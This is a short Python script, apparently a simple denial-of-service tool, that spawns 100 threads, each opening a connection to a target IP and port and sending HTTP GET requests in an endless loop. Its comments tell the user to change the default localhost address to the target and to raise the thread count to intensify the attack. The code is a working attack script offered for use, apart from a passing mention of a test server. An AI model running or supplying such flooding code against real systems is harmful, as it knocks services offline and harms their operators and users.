import socket
import threading

# Target details
target_ip = "127.0.0.1"  # Change this to the target IP
target_port = 8000  # Changed to 8000 where our test server will run

# Function to flood the target with requests
def dos_attack():
    try:
        # Create a socket object
        client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        client.settimeout(2)
        
        # Connect to the target server
        client.connect((target_ip, target_port))
        
        # Send a large number of requests to the target
        while True:
            # Sending a simple HTTP GET request
            client.send(b"GET / HTTP/1.1\r\n")
            client.send(b"Host: " + target_ip.encode() + b"\r\n\r\n")
            print(f"Sending request to {target_ip}:{target_port}")
    except Exception as e:
        print(f"Error: {e}")
    finally:
        client.close()

# Create multiple threads to simulate a large number of requests
def start_attack(threads_count):
    threads = []
    for _ in range(threads_count):
        thread = threading.Thread(target=dos_attack)
        threads.append(thread)
        thread.start()
    
    for thread in threads:
        thread.join()

if __name__ == "__main__":
    threads_count = 100  # Number of threads to create (Increase this to intensify the attack)
    print(f"Starting DoS attack on {target_ip}:{target_port} with {threads_count} threads...")
    start_attack(threads_count)